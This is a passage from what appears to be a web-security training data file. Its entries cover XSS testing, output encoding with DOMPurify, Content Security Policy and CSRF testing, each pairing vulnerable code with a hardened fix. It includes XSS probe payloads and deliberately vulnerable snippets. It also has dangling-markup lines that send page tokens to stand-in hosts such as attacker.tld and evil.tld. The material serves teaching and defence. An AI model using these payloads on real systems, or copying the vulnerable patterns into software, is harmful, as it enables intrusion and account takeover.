        "Map every untrusted source (HTTP params, stored fields, postMessage events, localStorage) to HTML/JS/URL sinks.",
        "Test context-specific canary strings ('\"><script>, javascript:alert(1), onfocus=alert(1) autofocus) to see which characters survive unencoded.",
        "Verify DOM sinks in browser DevTools using breakpoints on innerHTML, document.write, and location assignments.",
        "Confirm remediation by asserting textContent/safe URL parsing blocks execution and CSP blocks unexpected inline scripts.",
      ],
    },
    caveats: [
      {
        title: "HttpOnly cookies do NOT neutralize XSS impact",
        detail:
          "While HttpOnly stops document.cookie theft, XSS running in the victim's origin can still call authenticated APIs via fetch(), read CSRF tokens, change passwords/MFA emails, or capture keystrokes.",
        example:
          "Even when `document.cookie` is unreadable, script running in the victim origin can still call authenticated `fetch()` endpoints to change account settings.",
      },
      {
        title: "React/Vue/Angular auto-escaping does not protect href or escape hatches",
        detail:
          "JSX escapes text children safely, yet <a href={userUrl}> still allows javascript: payloads unless explicitly blocked, and dangerouslySetInnerHTML / v-html bypass all framework escaping.",
        example:
          "A React component using `dangerouslySetInnerHTML` or an unvalidated `href` prop bypasses JSX text escaping completely.",
      },
      {
        title: "SVG uploads served inline execute JavaScript",
        detail:
          "An uploaded avatar.svg served from the main origin with Content-Type: image/svg+xml runs embedded <script> tags as full same-origin XSS.",
        example:
          "Serving user-uploaded `image/svg+xml` files from the primary application origin lets embedded SVG scripts run with full origin access unless isolated on a separate sandbox domain.",
      },
    ],
    edgeCases: [
      {
        title: "Cross-Window postMessage DOM XSS",
        scenario:
          "A listener registers window.addEventListener('message', e => { el.innerHTML = e.data.html; }) without checking e.origin, allowing any external site opening the page in a popup or iframe to trigger XSS.",
        mitigation:
          "Always verify e.origin against an exact allowlist and render message payloads via textContent or JSON parsing rather than HTML sinks.",
        example:
          "A `window.addEventListener(\"message\", ...)` handler that omits an exact `event.origin` check and writes `event.data` to `innerHTML` allows any external window to inject markup.",
      },
      {
        title: "Blind XSS in Internal Admin or SIEM Dashboards",
        scenario:
          "A User-Agent header or customer support note contains an OAST XSS payload that stays dormant in logs until an internal analyst opens the ticket in an unescaped admin tool.",
        mitigation:
          "Apply strict output encoding and Content Security Policy across internal admin consoles, log viewers, and CRM tools, not only public portals.",
        example:
          "An unescaped internal admin viewer rendering `User-Agent` logs executes stored markup unless output encoding and strict `CSP` cover internal tools.",
      },
      {
        title: "Single-Page App Hash Fragment Leakage",
        scenario:
          "Payloads placed after # (location.hash) never appear in server HTTP logs or WAF inspection, yet client-side routers or legacy jQuery $(location.hash) selectors execute them.",
        mitigation:
          "Audit client-side DOM sinks with static rules (ESLint no-unsanitized) and enforce Trusted Types in browser headers.",
        example:
          "Inputs placed in `location.hash` never reach server logs or WAFs, so browser-side sink auditing and Trusted Types are needed to catch DOM flows.",
      },
    ],
    detection: [
      {
        source: "CSP violation reports (Reporting-Endpoints)",
        signal:
          "Unexpected bursts of blocked inline script or unauthorized script-origin reports clustered on a specific page route.",
        example:
          "Browser `Reporting-Endpoints` telemetry alerts on clustered `script-src` inline violations for a single route.",
      },
      {
        source: "WAF / reverse proxy logs",
        signal:
          "Requests containing HTML tag breakouts, inline event attributes, or `javascript:` URI schemes in query or body fields.",
        example:
          "Edge proxy telemetry flags anomalous markup tags or non-`https:` URI schemes inside query and body parameters.",
      },
      {
        source: "CI / SAST pipeline logs",
        signal:
          "New findings for unsafe DOM sinks (`innerHTML`, `dangerouslySetInnerHTML`, `document.write`) or unvalidated dynamic `href` bindings.",
        example:
          "ESLint or Semgrep fails CI when new code writes untrusted values to `innerHTML`, `document.write`, or unvalidated `href` props.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Run OWASP Juice Shop locally in Docker (`localhost:3000`) alongside PortSwigger XSS labs to analyze reflected, stored, and DOM sinks, then patch a local search banner component.",
      tools: ["Burp Suite", "Chrome DevTools", "DOM Invader", "OWASP Juice Shop (Docker)"],
      verificationSteps: [
        "Verify with a benign marker (`console.log(document.origin)`) whether reflected, stored, or DOM sinks interpret untrusted markup before patching.",
        "Confirm that a `javascript:` URI passed to a framework-rendered `<a>` tag is rejected by URL protocol allowlisting.",
        "Switch DOM output to `textContent` plus `URL` origin/protocol validation and confirm HTML markup renders strictly as inert text.",
        "Verify enforcing CSP blocks unexpected inline script execution and delivers a violation report in browser DevTools.",
      ],
    },
    relatedIds: [7, 8, 19, 30],
  },
  {
    id: 7,
    slug: "07-context-aware-encoding-sanitization",
    stageId: 1,
    title: "Context-Aware Output Encoding & HTML Sanitization",
    type: "Defensive",
    difficulty: "Foundation",
    summary:
      "Match the output encoder to each rendering context: HTML, attribute, JavaScript, URL, or CSS. Clean rich markup with an HTML sanitizer and enforce Trusted Types.",
    mentalModel:
      "Each output context parses text differently: HTML body, attributes, JavaScript strings, URLs, and CSS. No single escape function fits all of them. Encoding '<' as '&lt;' protects HTML text, not unquoted attributes or `javascript:` URLs. Match the encoder to the destination grammar. For rich HTML, use a Document Object Model (DOM) sanitizer that keeps only safe nodes.",
    instantExamples: {
      small:
        "Using `safeJsonForHtml()` to escape `<` as `\\u003c` keeps embedded JSON inside a `<script>` block from terminating the tag early.",
      tricky:
        "Encoding HTML at write time breaks `application/json` consumers and decays across parser updates; sanitize at render time with `DOMPurify` plus `Trusted Types`.",
    },
    standards: [
      "OWASP ASVS 5.0 V1.2 / V1.3 (Encoding & HTML Sanitization)",
      "OWASP Top 10:2025 A05 (Injection)",
      "OWASP XSS Prevention Cheat Sheet",
      "CWE-79 / CWE-116 (Improper Encoding or Escaping)",
    ],
    subtopics: [
      {
        title: "HTML Body and Quoted Attribute Encoding",
        explanation:
          "Inside HTML elements and double/single-quoted attributes, characters &, <, >, \", and ' must be converted to HTML entities; unquoted attributes are unsafe even with basic entity encoding because spaces break out.",
        keyMechanism:
          "Always quote HTML attributes and rely on auto-escaping template engines (React JSX, Jinja2 autoescape, Go html/template).",
        example:
          "Always quoting attributes (`title=\"...\"`) and using auto-escaping templates prevents space-delimited attribute breakout that basic HTML-body escaping misses.",
      },
      {
        title: "Safe JavaScript Data Hydration",
        explanation:
          "Embedding server JSON inside an inline <script> tag fails if the data contains </script>, <!--, or U+2028/U+2029 unless safely serialized or placed inside a non-executable JSON script block.",
        keyMechanism:
          "Serialize state into <script type=\"application/json\" id=\"state\"> (escaping < as \\u003c) and read it via JSON.parse(el.textContent).",
        example:
          "Placing escaped JSON inside `<script type=\"application/json\">` and reading it with `JSON.parse(el.textContent)` isolates data from JavaScript execution.",
      },
      {
        title: "URL Validation & CSS Context Protection",
        explanation:
          "URLs placed in href/src require strict protocol allowlisting (https:, http:, mailto:) before attribute encoding, while CSS values require strict property/color/unit validation rather than arbitrary strings.",
        keyMechanism:
          "Parse URLs with the WHATWG URL API and reject any protocol outside an explicit safe set.",
        example:
          "Validating user links with `new URL()` against an explicit `https:`, `http:`, or `mailto:` allowlist stops unsafe URI schemes before attribute rendering.",
      },
      {
        title: "DOM-Aware Sanitization & Trusted Types",
        explanation:
          "When users author rich HTML/Markdown, regex strippers fail; use an actively maintained parser-based sanitizer (DOMPurify / sanitize-html) and enforce W3C Trusted Types so raw strings cannot reach DOM sinks.",
        keyMechanism:
          "Enforce Content-Security-Policy: require-trusted-types-for 'script' and route rich HTML exclusively through a hardened DOMPurify policy.",
        example:
          "Enforcing `require-trusted-types-for 'script'` ensures every `innerHTML` write must pass through an approved `DOMPurify` policy.",
      },
    ],
    practicalExample: {
      title: "Hardening Server JSON Hydration and Rich HTML Rendering with DOMPurify & Trusted Types",
      scenario:
        "A dashboard embeds server user data into an HTML page and renders user-authored rich-text release notes on the client.",
      vulnerableOrAttack: {
        language: "html",
        filename: "release-notes.vulnerable.html",
        code: `<script>
  // Vulnerable 1: Raw JSON interpolation breaks out on "</script><script>alert(1)</script>"
  window.__USER__ = {"name": "Alice</script><script>alert(1)//"};
</script>
<div id="notes"></div>
<script>
  // Vulnerable 2: Naive regex stripping fails against <img src=x onerror=alert(1)>
  const rawHtml = userNotes.replace(/<script.*?>.*?<\\/script>/gi, "");
  document.getElementById("notes").innerHTML = rawHtml;
</script>`,
        annotation:
          "The HTML parser closes the <script> tag on '</script>' inside a JS string literal, and regex tag stripping ignores event handlers and nested tags.",
      },
      hardenedOrDefense: {
        language: "typescript",
        filename: "release-notes.safe.ts",
        code: `import DOMPurify from "dompurify";

const PURIFY_CONFIG = {
  ALLOWED_TAGS: ["b", "i", "em", "strong", "p", "ul", "li", "a", "code"],
  ALLOWED_ATTR: ["href", "rel"],
  FORBID_TAGS: ["svg", "math", "style"],
  ALLOW_DATA_ATTR: false,
};

// 1. Safe server-side JSON embedding helper (escape '<', '>', '&', and line separators)
export function safeJsonForHtml(data: unknown): string {
  return JSON.stringify(data)
    .replace(/</g, "\\\\u003c")
    .replace(/>/g, "\\\\u003e")
    .replace(/&/g, "\\\\u0026")
    .replace(/\\u2028/g, "\\\\u2028")
    .replace(/\\u2029/g, "\\\\u2029");
}

// 2. Client-side Trusted Types + hardened DOMPurify policy
const sanitizerPolicy = window.trustedTypes
  ? window.trustedTypes.createPolicy("rich-notes", {
      createHTML: (dirty: string) => DOMPurify.sanitize(dirty, PURIFY_CONFIG),
    })
  : null;

export function renderReleaseNotes(container: HTMLElement, dirtyHtml: string) {
  const safeHtml = sanitizerPolicy
    ? sanitizerPolicy.createHTML(dirtyHtml)
    : DOMPurify.sanitize(dirtyHtml, PURIFY_CONFIG);
  container.innerHTML = safeHtml as string;
}`,
        annotation:
          "Escaping `<` as literal `\\u003c` neutralizes `</script>` breakout during hydration, while Trusted Types forces `innerHTML` through a strict DOMPurify allowlist excluding foreign SVG/MathML namespaces.",
      },
      walkthrough: [
        "Inventory every server template and client DOM sink to classify its exact context (HTML text, quoted attribute, script data, URL, or rich HTML).",
        "Replace inline JS variable assignments with escaped <script type=\"application/json\"> data blocks.",
        "Configure DOMPurify with minimal ALLOWED_TAGS and ALLOWED_ATTR, disallowing SVG/MathML namespaces unless explicitly needed.",
        "Enable Trusted Types via CSP (require-trusted-types-for 'script') so unguarded innerHTML assignments throw a TypeError in testing and production.",
      ],
    },
    caveats: [
      {
        title: "Never sanitize HTML on input and assume it stays safe",
        detail:
          "Encoding/sanitizing only at write time fails when consumers change contexts (e.g., JSON API vs. HTML vs. CSV export) or when a sanitizer bug is later patched. Always sanitize/encode at the rendering boundary.",
        example:
          "Storing HTML-encoded text corrupts `application/json` or CSV exports and cannot retroactively fix sanitizer parser bugs; encode at the output sink.",
      },
      {
        title: "Outdated DOMPurify versions are vulnerable to browser parser shifts",
        detail:
          "Browser HTML5 parsing updates periodically alter edge-case namespace handling, requiring timely DOMPurify upgrades in your dependency lockfile.",
        example:
          "Pinning an old `dompurify` version in the lockfile can leave namespace-parsing gaps after browser engines update HTML5 parsing rules.",
      },
      {
        title: "Safe HTML inside Markdown still requires HTML sanitization",
        detail:
          "Most Markdown parsers (marked, markdown-it) permit raw inline HTML or javascript: links by default; pipe rendered Markdown HTML through DOMPurify.",
        example:
          "Rendering Markdown with default inline HTML enabled permits unsafe elements unless the compiled HTML passes through `DOMPurify`.",
      },
    ],
    edgeCases: [
      {
        title: "Mutation XSS (mXSS) via Namespace Switching",
        scenario:
          "Certain combinations of <math>, <svg>, <noscript>, or <style> parse innocently during sanitization, then re-parse into active <img onerror=...> tags when inserted into the live DOM via innerHTML.",
        mitigation:
          "Keep DOMPurify current, forbid foreign namespaces (SVG/MathML) in user rich-text configs (FORBID_TAGS: ['svg', 'math', 'style']), or use browser Sanitizer API / strict CSP.",
        example:
          "Nested foreign-namespace tags like `<svg>` or `<math>` can re-parse differently when inserted into the live DOM unless excluded via `FORBID_TAGS`.",
      },
      {
        title: "Unquoted Attribute Breakout",
        scenario:
          "A template renders <div class={{userClass}}> where HTML entity encoding replaces < and >, yet an input like 'foo onmouseover=alert(1)' breaks out using a space.",
        mitigation:
          "Always wrap every HTML attribute in double quotes and validate attribute tokens like CSS classes against strict alphanumeric allowlists.",
        example:
          "Rendering `<div class={{userClass}}>` without quotes lets whitespace introduce new attributes even when angle brackets are entity-encoded.",
      },
      {
        title: "Server-Side Sanitization Mismatch with Client DOM",
        scenario:
          "Sanitizing HTML with a non-HTML5 server library (like older regex/XML parsers) creates parsing discrepancies compared to Chromium's HTML5 parser.",
        mitigation:
          "Use an HTML5-spec-compliant parser (e.g., Bleach/nh3, sanitize-html with htmlparser2, or DOMPurify with JSDOM/browser) and backstop with CSP.",
        example:
          "Non-HTML5 server cleaners diverge from browser DOM parsing; use an HTML5-compliant sanitizer (`DOMPurify`, `nh3`) backed by `CSP`.",
      },
    ],
    detection: [
      {
        source: "CSP / Trusted Types violation reports",
        signal:
          "Browser `require-trusted-types-for 'script'` violations identifying raw string assignments to `innerHTML` or `document.write` sinks.",
        example:
          "Browser Trusted Types telemetry logs a violation whenever unguarded code assigns a plain string to `innerHTML`.",
      },
      {
        source: "CI / SAST pipeline logs",
        signal:
          "ESLint (`no-unsanitized`) or Semgrep alerts on unescaped template interpolation, raw HTML helpers, or disabled auto-escaping.",
        example:
          "Static checks flag disabled template auto-escaping or `no-unsanitized` sink violations during pull-request review.",
      },
      {
        source: "Dependency / SCA advisory alerts",
        signal:
          "Outdated HTML sanitizer releases (`dompurify`, `sanitize-html`) flagged for namespace-parsing or mXSS regressions.",
        example:
          "SCA tooling alerts when the lockfile pins an outdated `dompurify` or `sanitize-html` release with a known parser advisory.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Configure Trusted Types + DOMPurify in a local web app on `localhost`, test namespace-switching mXSS inputs, and verify Trusted Types blocks raw `innerHTML` calls.",
      tools: ["DOMPurify", "Chrome DevTools (Trusted Types)", "ESLint eslint-plugin-no-unsanitized", "Semgrep"],
      verificationSteps: [
        "Confirm `</script>` inside hydrated JSON data renders safely as escaped text without closing the script block.",
        "Attempt direct `el.innerHTML = userStr` in DevTools with Trusted Types enabled and confirm `TypeError` rejection.",
        "Submit foreign-namespace `<svg>` and `<math>` markup to the DOMPurify config and verify both tags are stripped.",
        "Run ESLint/Semgrep in CI against a test branch introducing raw `innerHTML` and confirm the build fails.",
      ],
    },
    relatedIds: [6, 8, 5, 19],
  },
  {
    id: 8,
    slug: "08-content-security-policy",
    stageId: 1,
    title: "Content Security Policy (CSP)",
    type: "Defensive",
    difficulty: "Intermediate",
    summary:
      "Use a browser Content Security Policy (CSP) to allow only trusted script sources, frame ancestors, base URIs, and network endpoints. CSP limits cross-site scripting (XSS) damage and blocks clickjacking.",
    mentalModel:
      "Careful encoding still misses bugs in large frontends. CSP is a browser-enforced second layer. The server stops trusting all scripts and requests by default. It sends a fresh cryptographic nonce or hash with every response. The browser runs only scripts with that nonce and treats injected <script> tags and inline handlers as plain text.",
    instantExamples: {
      small:
        "Sending `script-src 'nonce-<rand>' 'strict-dynamic'; object-src 'none'; base-uri 'none'` blocks injected inline scripts that lack the response's single-use nonce.",
      tricky:
        "Caching a nonced HTML response at a CDN serves the exact same nonce to every visitor, defeating nonce unpredictability unless `Cache-Control: no-store` is set.",
    },
    standards: [
      "W3C Content Security Policy Level 3",
      "OWASP ASVS 5.0 V3.4.3 (Content Security Policy)",
      "OWASP Top 10:2025 A02 (Security Misconfiguration)",
      "CWE-693 (Protection Mechanism Failure)",
    ],
    subtopics: [
      {
        title: "Strict Nonce-Based CSP & 'strict-dynamic'",
        explanation:
          "Allowlist-based CSPs (listing domains like *.googleapis.com) are routinely bypassed via JSONP endpoints or legacy JS libraries; modern Strict CSP binds execution to a single-use cryptographic nonce and propagates trust to dynamically loaded scripts via 'strict-dynamic'.",
        keyMechanism:
          "Generate a 128-bit+ CSPRNG nonce per HTTP response and pair script-src 'nonce-<rand>' 'strict-dynamic' with 'unsafe-inline' ignored by CSP3 browsers.",
        example:
          "Generating a fresh 128-bit nonce per response with `'strict-dynamic'` replaces brittle CDN domain allowlists that can host legacy JSONP gadgets.",
      },
      {
        title: "Locking Down Non-Script Injection Vectors",
        explanation:
          "Attackers exploit missing directives like object-src (Flash/PDF plugins) or base-uri (hijacking relative script URLs with <base href=...>) even when script-src is strict.",
        keyMechanism:
          "Always include object-src 'none' and base-uri 'none' (or 'self') alongside script-src.",
        example:
          "Adding `base-uri 'none'` and `object-src 'none'` stops an injected `<base>` tag from redirecting relative script loads to an external host.",
      },
      {
        title: "Framing & Form Navigation Controls",
        explanation:
          "CSP replaces legacy X-Frame-Options with frame-ancestors and constrains where HTML forms can submit credentials via form-action.",
        keyMechanism:
          "Set frame-ancestors 'none' (or explicit trusted parent origins) and restrict form-action 'self'.",
        example:
          "Setting `frame-ancestors 'none'` and `form-action 'self'` prevents cross-origin framing and constrains where HTML forms can submit data.",
      },
      {
        title: "Safe Rollout with Report-Only & Reporting-Endpoints",
        explanation:
          "Deploying an enforcing CSP blindly breaks analytics tags or inline styles; teams first deploy Content-Security-Policy-Report-Only to collect violation telemetry before flipping to enforcement.",
        keyMechanism:
          "Use Reporting-Endpoints and report-to directives to capture blocked URIs and script samples in production.",
        example:
          "Deploying `Content-Security-Policy-Report-Only` with `Reporting-Endpoints` surfaces legitimate analytics or style conflicts before switching to enforcement.",
      },
    ],
    practicalExample: {
      title: "Upgrading a Bypassable CDN Allowlist CSP to a Per-Request Nonce Strict CSP",
      scenario:
        "A web application uses an allowlist CSP that permits 'unsafe-inline' and a broad CDN domain containing JSONP endpoints.",
      vulnerableOrAttack: {
        language: "http",
        filename: "csp-weak.http",
        code: `HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=3600
Content-Security-Policy: default-src 'self'; script-src 'self' 'unsafe-inline' https://cdn.example.net

# Weakness 1: 'unsafe-inline' permits injected inline script tags and event handlers.
# Weakness 2: Broad CDN allowlists permit hosted JSONP or legacy JS template gadgets.
# Weakness 3: Missing object-src, base-uri, and frame-ancestors leave plugin, base-tag, and framing gaps.`,
        annotation:
          "Broad domain allowlists, `'unsafe-inline'`, and omitted `base-uri`/`object-src`/`frame-ancestors` directives leave the browser exposed to inline injection and CDN gadget bypasses.",
      },
      hardenedOrDefense: {
        language: "typescript",
        filename: "csp-middleware.ts",
        code: `import crypto from "node:crypto";
import type { NextFunction, Request, Response } from "express";

export function strictCspMiddleware(req: Request, res: Response, next: NextFunction) {
  const nonce = crypto.randomBytes(16).toString("base64");
  res.locals.cspNonce = nonce;

  const policy = [
    "default-src 'none'",
    \`script-src 'nonce-\${nonce}' 'strict-dynamic' https: 'unsafe-inline'\`,
    \`style-src 'self' 'nonce-\${nonce}'\`,
    "img-src 'self' data: https:",
    "connect-src 'self' https://api.example.internal",
    "font-src 'self'",
    "object-src 'none'",
    "base-uri 'none'",
    "frame-ancestors 'none'",
    "form-action 'self'",
    "require-trusted-types-for 'script'",
    "report-to csp-endpoint",
  ].join("; ");

  res.setHeader("Cache-Control", "no-store");
  res.setHeader("Reporting-Endpoints", 'csp-endpoint="https://app.example.internal/api/csp-report"');
  res.setHeader("Content-Security-Policy", policy);
  next();
}`,
        annotation:
          "Issues a fresh 128-bit nonce with `Cache-Control: no-store` (preventing nonce caching), uses an absolute `Reporting-Endpoints` URL per W3C spec, and enforces `'strict-dynamic'`, `object-src 'none'`, `base-uri 'none'`, and Trusted Types.",
      },
      walkthrough: [
        "Audit current CSP headers with Google CSP Evaluator to flag 'unsafe-inline', 'unsafe-eval', wildcards, and JSONP-hosting CDNs.",
        "Eliminate inline event handlers (onclick=) and javascript: URIs, moving inline boot scripts to nonced <script nonce='...'> tags.",
        "Deploy Content-Security-Policy-Report-Only first, inspect violation reports, and ensure CDN/reverse-proxy caching never caches a response containing a nonce.",
        "Promote the policy to enforcing Content-Security-Policy and add require-trusted-types-for 'script' for DOM XSS hardening.",
      ],
    },
    caveats: [
      {
        title: "Caching HTML with a nonce completely breaks Strict CSP",
        detail:
          "If Cloudflare, Varnish, or Next.js ISR caches an HTML document containing a nonce, every user receives the exact same nonce, allowing attackers to read the nonce and execute injected scripts. Nonced HTML must be dynamic (Cache-Control: no-store) or use script hashes.",
        example:
          "An ISR or CDN cache returning `Age: 120` on a nonced HTML page reuses a predictable nonce across users until `Cache-Control: no-store` is enforced.",
      },
      {
        title: "Static single-page apps cannot issue dynamic per-request nonces without edge workers",
        detail:
          "For static S3/GitHub Pages SPAs, use SHA-256/SHA-384 script hashes in CSP or inject per-response nonces via an edge function (Cloudflare Worker / Lambda@Edge).",
        example:
          "Static SPAs on object storage cannot mint dynamic nonces alone; enforce `sha256-...` script hashes or inject per-response nonces via an edge worker.",
      },
      {
        title: "Wildcard img-src or connect-src allows dangling markup exfiltration",
        detail:
          "If HTML injection occurs without script execution, an unclosed <img src='https://attacker.tld/? can capture following page tokens unless img-src is restricted or markup is encoded.",
        example:
          "Allowing `img-src *` lets unclosed injected image markup transmit nearby page text to arbitrary hosts unless `img-src` is tightened.",
      },
    ],
    edgeCases: [
      {
        title: "form-action Blocking OAuth / SAML IdP Redirects",
        scenario:
          "Setting form-action 'self' causes Chromium browsers to block a login flow when a server redirects (302) a form submission to an external Identity Provider URL.",
        mitigation:
          "Perform OAuth authorization redirects via standard GET navigation or explicitly include the trusted IdP origin in form-action.",
        example:
          "Enforcing `form-action 'self'` blocks a login form that follows an HTTP `302` redirect to an external identity provider unless the IdP origin is explicitly listed.",
      },
      {
        title: "Dangling Markup Injection Bypassing script-src",
        scenario:
          "An attacker injects <img src='https://evil.tld/log? into a page containing a hidden CSRF token input, exfiltrating everything up to the next single quote.",
        mitigation:
          "Encode HTML attributes properly, tighten img-src to 'self' or trusted image origins, and avoid placing secrets inside HTML attributes.",
        example:
          "An unclosed HTML tag injected before a hidden token field can leak subsequent markup into an external image request if `img-src` is overly broad.",
      },
      {
        title: "CSP Bypass via AngularJS / Client Template Gadgets Inside 'self'",
        scenario:
          "When 'unsafe-eval' is absent but an older client-side template engine is bundled in 'self', HTML injection inside a template mount node triggers CSTI without new <script> tags.",
        mitigation:
          "Avoid mixing untrusted HTML into client-framework mount containers and remove legacy template libraries from production bundles.",
        example:
          "Injecting template syntax inside a legacy client-framework mount node can evaluate expressions via allowed `'self'` bundles without adding new `<script>` tags.",
      },
    ],
    detection: [
      {
        source: "CSP reporting endpoint telemetry",
        signal:
          "Aggregated `report-to` JSON violations alerting on sudden spikes in blocked `script-src`, `base-uri`, or `frame-ancestors` directives.",
        example:
          "Reporting telemetry alerts when `report-to` receives a burst of blocked `script-src` or `base-uri` events on a production route.",
      },
      {
        source: "Synthetic HTTP header monitoring",
        signal:
          "Scheduled header audits flagging missing CSP headers, reintroduction of `'unsafe-eval'`, or identical nonces across consecutive requests.",
        example:
          "Synthetic checks alert if two consecutive responses share the same CSP nonce or reintroduce `'unsafe-eval'`.",
      },
      {
        source: "CDN / reverse proxy cache telemetry",
        signal:
          "Alerts when nonced HTML responses return shared cache-hit indicators (`Age > 0` or `X-Cache: HIT`), exposing static nonce reuse.",
        example:
          "Edge cache monitoring triggers an alert when a nonced HTML route returns `X-Cache: HIT` or `Age > 0`.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Evaluate a local Express app's CSP on `localhost` with Google CSP Evaluator, migrate it from an allowlist to a nonce-based Strict CSP in Report-Only mode, and collect violation reports locally.",
      tools: ["Google CSP Evaluator", "Chrome DevTools Security/Console", "Burp Suite", "Reporting API"],
      verificationSteps: [
        "Inject an un-nonced inline `<script>` and `<base>` element into a local test sink and verify browser console blocks both under the enforcing CSP.",
        "Issue two consecutive `curl -I` requests and confirm each returns a distinct random nonce plus `Cache-Control: no-store`.",
        "Inspect local `/api/csp-report` logs to verify violation JSON arrives with `blocked-uri` and `effective-directive` fields.",
        "Confirm Google CSP Evaluator reports zero high-severity findings and verifies `object-src 'none'`, `base-uri 'none'`, and `frame-ancestors 'none'`.",
      ],
    },
    relatedIds: [6, 7, 11, 21],
  },
  {
    id: 9,
    slug: "09-csrf-testing",
    stageId: 1,
    title: "Cross-Site Request Forgery (CSRF) Testing",
    type: "Offensive",
    difficulty: "Foundation",
    summary:
      "Test whether an attacker site can make an authenticated browser send state-changing requests without user intent. The browser sends these requests with its ambient session credentials.",
    mentalModel:
      "Browsers attach ambient credentials (cookies, HTTP Basic auth, client certificates) to many cross-site requests. A form, image, or redirect can trigger these requests. If the server authorizes a state change with cookies alone and does not check request intent, any page can forge actions for the victim. Defenses add proof of intent: a Cross-Site Request Forgery (CSRF) token, a custom header, or SameSite cookie isolation.",
    instantExamples: {
      small:
        "A cookie-authenticated `POST /api/account/email` route without CSRF or Fetch Metadata checks executes forged cross-site form requests silently.",
      tricky:
        "An API expecting JSON can still be invoked without a CORS preflight if the server parses `Content-Type: text/plain` bodies as JSON instead of returning HTTP `415`.",
    },
    standards: [
      "OWASP Top 10:2025 A01 (Broken Access Control)",
      "OWASP ASVS 5.0 V3.5 (CSRF)",
      "CWE-352 (Cross-Site Request Forgery)",
      "MITRE ATT&CK T1185 (Browser Session Hijacking)",
    ],
    subtopics: [
      {
        title: "GET & Simple Form-POST CSRF",
        explanation:
          "State-changing GET routes are exploitable via a simple <img> or link navigation, while standard POST forms auto-submit silently inside a hidden iframe or popup without user clicks.",
        keyMechanism:
          "Auto-submit an HTML <form method='POST'> targeting the victim endpoint from an attacker page.",
        example:
          "Any state-changing action mapped to `GET` or an unprotected form `POST` runs automatically whenever a browser sends ambient session cookies cross-site.",
      },
      {
        title: "JSON Content-Type Downgrade (text/plain Smuggling)",
        explanation:
          "Fetch requests with Content-Type: application/json trigger a CORS preflight OPTIONS check, which blocks cross-site CSRF. However, if the backend parses JSON bodies regardless of Content-Type, an HTML form using enctype='text/plain' bypasses preflight completely.",
        keyMechanism:
          "Because `text/plain` is a CORS-safelisted media type, a cross-site HTML form submits without an OPTIONS preflight when the server parses raw bodies as JSON.",
        example:
          "Checking `req.is(\"application/json\")` and returning HTTP `415` prevents `text/plain` cross-site submissions from bypassing CORS preflight.",
      },
      {
        title: "Token & Origin Check Bypass Testing",
        explanation:
          "Testing goes beyond missing tokens: check whether tokens are tied to the session, accepted when empty or omitted, bypassed by switching POST to GET/PUT, or left unvalidated when Referer is stripped via meta referrer policy.",
        keyMechanism:
          "Replay another user's CSRF token, remove the token parameter entirely, or suppress Referer using <meta name='referrer' content='no-referrer'>.",
        example:
          "Verifying a non-empty `X-CSRF-Token` bound to `req.session.id` across every mutating verb (`POST`, `PUT`, `DELETE`) closes weak verifier bypasses.",
      },
      {
        title: "Login & OAuth Account-Linking CSRF",
        explanation:
          "Missing CSRF protection on login or OAuth callback endpoints lets attackers force a victim's browser into the attacker's account (to harvest saved searches/payment cards) or link the attacker's social login to the victim's account.",
        keyMechanism:
          "Omit or replay the OAuth state parameter on /auth/callback to bind an attacker's identity to the victim session.",
        example:
          "Binding a fresh single-use `state` nonce to the browser session before redirecting to an OAuth provider blocks cross-site account-linking on `/auth/callback`.",
      },
    ],
    practicalExample: {
      title: "Exploiting a JSON Endpoint via Content-Type Downgrade (text/plain Form CSRF)",
      scenario:
        "An account-email update endpoint expects JSON and relies only on session cookies without an anti-CSRF token or strict Content-Type enforcement.",
      vulnerableOrAttack: {
        language: "typescript",
        filename: "account-email.vulnerable.ts",
        code: `import type { Request, Response } from "express";

export async function updateEmail(req: Request, res: Response) {
  // Vulnerable 1: Parses raw text/plain bodies as JSON without checking Content-Type
  const rawBody = typeof req.body === "string" ? req.body : JSON.stringify(req.body);
  const payload = JSON.parse(rawBody);
  // Vulnerable 2: Relies solely on ambient session cookies; no Fetch Metadata or CSRF token check
  // A cross-site HTML form using enctype="text/plain" bypasses CORS preflight completely
  await updateUserEmail(req.session.userId, payload.email);
  return res.json({ status: "updated" });
}`,
        annotation:
          "Parsing `text/plain` bodies as JSON without checking `Content-Type`, `Sec-Fetch-Site`, or a session-bound anti-CSRF token lets simple cross-site forms bypass CORS preflight.",
      },
      hardenedOrDefense: {
        language: "typescript",
        filename: "account-email.safe.ts",
        code: `import type { Request, Response } from "express";
import { verifyCsrfToken } from "./csrf";

export async function updateEmail(req: Request, res: Response) {
  // 1. Enforce exact JSON media type (forces CORS preflight cross-origin)
  if (!req.is("application/json")) {
    return res.status(415).json({ error: "Unsupported Media Type" });
  }
  // 2. Reject cross-site browser requests via Fetch Metadata
  if (req.get("sec-fetch-site") === "cross-site") {
    return res.status(403).json({ error: "Cross-site request blocked" });
  }
  // 3. Validate session-bound anti-CSRF token
  if (!verifyCsrfToken(req.session.id, req.get("x-csrf-token"))) {
    return res.status(403).json({ error: "Invalid CSRF token" });
  }
  // Proceed with authenticated email update...
  return res.json({ status: "updated" });
}`,
        annotation:
          "Enforcing strict Content-Type, checking Sec-Fetch-Site, and verifying a session-bound CSRF token defeats both simple forms and text/plain downgrades.",
      },
      walkthrough: [
        "Inspect all state-changing endpoints and session cookies (checking HttpOnly, Secure, SameSite attributes).",
        "Test removing the CSRF token, substituting a token from a second test account, or flipping HTTP method from POST to GET.",
        "For JSON endpoints, attempt sending text/plain form payloads and fetch(..., { mode: 'no-cors' }) requests.",
        "Test OAuth/SSO callbacks by dropping or replaying the state parameter to verify account-linking CSRF resistance.",
      ],
    },
    caveats: [
      {
        title: "Bearer tokens in Authorization headers are naturally immune to CSRF unless auto-attached",
        detail:
          "If an SPA stores JWTs in memory and explicitly sends Authorization: Bearer <token>, third-party sites cannot attach that header automatically. However, storing the JWT in a cookie reintroduces CSRF.",
        example:
          "Moving a JWT from an explicit `Authorization: Bearer` header into an automatic cookie immediately reintroduces cross-site request forgery exposure.",
      },
      {
        title: "SameSite=Lax does not stop state-changing GET requests",
        detail:
          "Top-level navigations (window.open or <a> clicks) carry SameSite=Lax cookies; any state change triggered on GET remains fully exploitable.",
        example:
          "A top-level link navigation still attaches `SameSite=Lax` cookies, so a `GET /account/confirm` route that mutates state remains exposed.",
      },
      {
        title: "Referer-only checks fail behind privacy proxies and no-referrer policies",
